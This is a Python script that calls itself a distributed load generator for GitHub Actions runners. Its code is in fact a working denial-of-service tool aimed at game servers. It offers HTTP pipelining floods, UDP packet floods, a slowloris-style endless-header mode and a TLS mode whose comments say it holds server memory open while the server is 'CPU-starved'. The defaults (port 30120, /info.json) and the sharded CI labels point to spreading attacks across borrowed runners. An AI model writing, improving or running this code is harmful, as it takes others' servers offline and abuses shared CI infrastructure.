#!/usr/bin/env python3
"""Distributed load generator for GitHub Actions runners (stdlib only)."""
import argparse, os, random, socket, sys, threading, time


def http_worker(host, port, path, stop_evt, stats, lock, pipeline):
    req = ("GET %s HTTP/1.1\r\nHost: %s:%d\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n"
           "Accept-Encoding: identity\r\nConnection: keep-alive\r\n\r\n" % (path, host, port)).encode()
    batch = req * max(1, pipeline)
    l_req = 0
    l_bytes = 0
    l_fail = 0
    l_flush = time.time()
    while not stop_evt.is_set():
        s = None
        try:
            s = socket.create_connection((host, port), timeout=4.0)
            try:
                s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except Exception:
                pass
            s.settimeout(0.2)
            s.sendall(batch)
            l_req += pipeline
            last_send = time.time()
            while not stop_evt.is_set():
                got = 0
                closed = False
                for _ in range(32):
                    try:
                        b = s.recv(524288)
                    except socket.timeout:
                        break
                    if not b:
                        closed = True
                        break
                    got += len(b)
                l_bytes += got
                if closed:
                    raise ConnectionError("closed")
                now = time.time()
                if now - last_send > 0.03:
                    s.sendall(batch)
                    last_send = now
                    l_req += pipeline
                if now - l_flush > 1.0:
                    with lock:
                        stats["req"] += l_req; stats["bytes"] += l_bytes; stats["fail"] += l_fail
                    l_req = l_bytes = l_fail = 0
                    l_flush = now
        except Exception:
            l_fail += 1
            if s:
                try:
                    s.close()
                except Exception:
                    pass
            time.sleep(0.005)
        if time.time() - l_flush > 1.0:
            with lock:
                stats["req"] += l_req; stats["bytes"] += l_bytes; stats["fail"] += l_fail
            l_req = l_bytes = l_fail = 0
            l_flush = time.time()
    if l_req or l_bytes or l_fail:
        with lock:
            stats["req"] += l_req; stats["bytes"] += l_bytes; stats["fail"] += l_fail


def udp_worker(host, port, stop_evt, stats, lock, size, pps_per_thread):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 20)
    except Exception:
        pass
    s.setblocking(False)
    dst = (host, port)
    prefix = b"\x80\x00\x00\x00"  # ENet-ish header
    interval = 1.0 / max(1, pps_per_thread) if pps_per_thread > 0 else 0
    nxt = time.perf_counter()
    while not stop_evt.is_set():
        payload = (prefix + os.urandom(max(8, size - 4)))[:size]
        try:
            s.sendto(payload, dst)
            with lock:
                stats["pkts"] += 1
                stats["bytes"] += size
        except BlockingIOError:
            time.sleep(0.0005)
        except Exception:
            with lock:
                stats["fail"] += 1
        if interval:
            nxt += interval
            now = time.perf_counter()
            if nxt > now:
                if nxt - now > 0.002:
                    time.sleep(nxt - now)
            else:
                nxt = now
    s.close()


def trickle_worker(host, port, stop_evt, stats, lock, target, drip, chunk):
    s = None
    sent = 0
    events = 0
    try:
        s = socket.create_connection((host, port), timeout=10.0)
        s.settimeout(10.0)
        try:
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass
        s.sendall(b"GET /dynamic.json HTTP/1.1\r\nHost: %s:%d\r\nX-Junk: " % (host.encode(), port))
        with lock:
            stats["conns"] += 1
        blk = b"A" * max(1, chunk)
        l_fill = 0
        while sent < target and not stop_evt.is_set():
            n = min(chunk, target - sent)
            s.sendall(blk[:n])
            sent += n
            l_fill += n
            if l_fill >= 512 * 1024:
                with lock:
                    stats["fill"] += l_fill
                l_fill = 0
        if l_fill:
            with lock:
                stats["fill"] += l_fill
        with lock:
            stats["filled_conns"] += 1
        while not stop_evt.is_set() and sent < 5200000:
            s.sendall(b"A")
            sent += 1
            events += 1
            if events % 16 == 0:
                with lock:
                    stats["events"] += 16
            time.sleep(drip)
    except Exception:
        with lock:
            stats["fail"] += 1
    finally:
        if s:
            try: s.close()
            except Exception: pass


def mumble_worker(host, port, stop_evt, stats, lock, mb):
    import ssl
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    cap = int(mb * 1024 * 1024) if mb > 0 else (1 << 60)
    chunk = b"A" * 262144
    while not stop_evt.is_set():
        t = None
        sent = 0
        try:
            s = socket.create_connection((host, port), timeout=10.0)
            s.settimeout(10.0)
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 << 20)
            except Exception:
                pass
            t = ctx.wrap_socket(s)
            t.sendall(b"\x00\x00\xff\xff\xff\x00")
            # keep the connection alive while the server is CPU-starved: do NOT drop
            # it on short send stalls (that used to free the server's buffer every ~60s)
            t.settimeout(180.0)
            with lock:
                stats["conns"] += 1
            while not stop_evt.is_set() and sent < cap:
                t.sendall(chunk)
                sent += len(chunk)
                with lock:
                    stats["bytes"] += len(chunk)
            with lock:
                stats["filled_conns"] += 1
            # hold memory open and drip so server keeps the stream alive
            while not stop_evt.is_set():
                time.sleep(0.2)
                try:
                    t.sendall(b"A")
                    sent += 1
                except Exception:
                    break
        except Exception:
            with lock:
                stats["fail"] += 1
            if not stop_evt.is_set():
                time.sleep(0.5)
        finally:
            if t:
                try: t.close()
                except Exception: pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=30120)
    ap.add_argument("--secs", type=int, default=120)
    ap.add_argument("--mode", choices=["http", "udp", "trickle", "mumble"], default="http")
    ap.add_argument("--threads", type=int, default=48)
    ap.add_argument("--pipeline", type=int, default=16)
    ap.add_argument("--path", default="/info.json")
    ap.add_argument("--pps", type=int, default=0)
    ap.add_argument("--size", type=int, default=1200)
    ap.add_argument("--target", type=int, default=4200000)
    ap.add_argument("--drip", type=float, default=0.1)
    ap.add_argument("--chunk", type=int, default=4096)
    ap.add_argument("--mb", type=int, default=64)
    ap.add_argument("--label", default="shard")
    a = ap.parse_args()
    stop_evt = threading.Event()
    stats = {"req": 0, "pkts": 0, "bytes": 0, "fail": 0, "conns": 0, "fill": 0, "filled_conns": 0, "events": 0}
    lock = threading.Lock()
    ths = []
    for i in range(a.threads):
        if a.mode == "http":
            t = threading.Thread(target=http_worker, daemon=True,
                                 args=(a.host, a.port, a.path, stop_evt, stats, lock, a.pipeline))
        elif a.mode == "trickle":
            t = threading.Thread(target=trickle_worker, daemon=True,
                                 args=(a.host, a.port, stop_evt, stats, lock, a.target, a.drip, a.chunk))
        elif a.mode == "mumble":
            t = threading.Thread(target=mumble_worker, daemon=True,
                                 args=(a.host, a.port, stop_evt, stats, lock, a.mb))
        else:
            pps = a.pps // max(1, a.threads) if a.pps > 0 else 0
            t = threading.Thread(target=udp_worker, daemon=True,
                                 args=(a.host, a.port, stop_evt, stats, lock, a.size, pps))
        t.start(); ths.append(t)
    t0 = time.time()
    last = 0
    while time.time() - t0 < a.secs:
        time.sleep(1)
        el = time.time() - t0
        if int(el) >= last + 5:
            last = int(el)
            with lock:
                if a.mode == "http":
                    print("[%s] %ds req=%d (%.0f/s) rx=%.1fMB fail=%d" % (
                        a.label, last, stats["req"], stats["req"] / max(el, 0.1),
                        stats["bytes"] / 1e6, stats["fail"]), flush=True)
                elif a.mode == "trickle":
                    print("[%s] %ds conns=%d filled=%d fill~%.1fMB events=%d fail=%d" % (
                        a.label, last, stats["conns"], stats["filled_conns"], stats["fill"] / 1e6,
                        stats["events"], stats["fail"]), flush=True)
                elif a.mode == "mumble":
                    print("[%s] %ds conns=%d filled=%d sent=%.1fMB fail=%d" % (
                        a.label, last, stats["conns"], stats["filled_conns"],
                        stats["bytes"] / 1e6, stats["fail"]), flush=True)
                else:
                    print("[%s] %ds pkts=%d (%.0f/s) tx=%.1fMB fail=%d" % (
                        a.label, last, stats["pkts"], stats["pkts"] / max(el, 0.1),
                        stats["bytes"] / 1e6, stats["fail"]), flush=True)
    stop_evt.set()
    for t in ths:
        t.join(timeout=3.0)
    el = max(1.0, time.time() - t0)
    with lock:
        if a.mode == "http":
            print("[%s] DONE req=%d (%.0f/s) rx=%.1fMB fail=%d" % (
                a.label, stats["req"], stats["req"] / el, stats["bytes"] / 1e6, stats["fail"]), flush=True)
        elif a.mode == "trickle":
            print("[%s] DONE conns=%d filled=%d fill~%.1fMB events=%d fail=%d" % (
                a.label, stats["conns"], stats["filled_conns"], stats["fill"] / 1e6,
                stats["events"], stats["fail"]), flush=True)
        elif a.mode == "mumble":
            print("[%s] DONE conns=%d filled=%d sent=%.1fMB fail=%d" % (
                a.label, stats["conns"], stats["filled_conns"],
                stats["bytes"] / 1e6, stats["fail"]), flush=True)
        else:
            print("[%s] DONE pkts=%d (%.0f/s) tx=%.1fMB fail=%d" % (
                a.label, stats["pkts"], stats["pkts"] / el, stats["bytes"] / 1e6, stats["fail"]), flush=True)


if __name__ == "__main__":
    main()
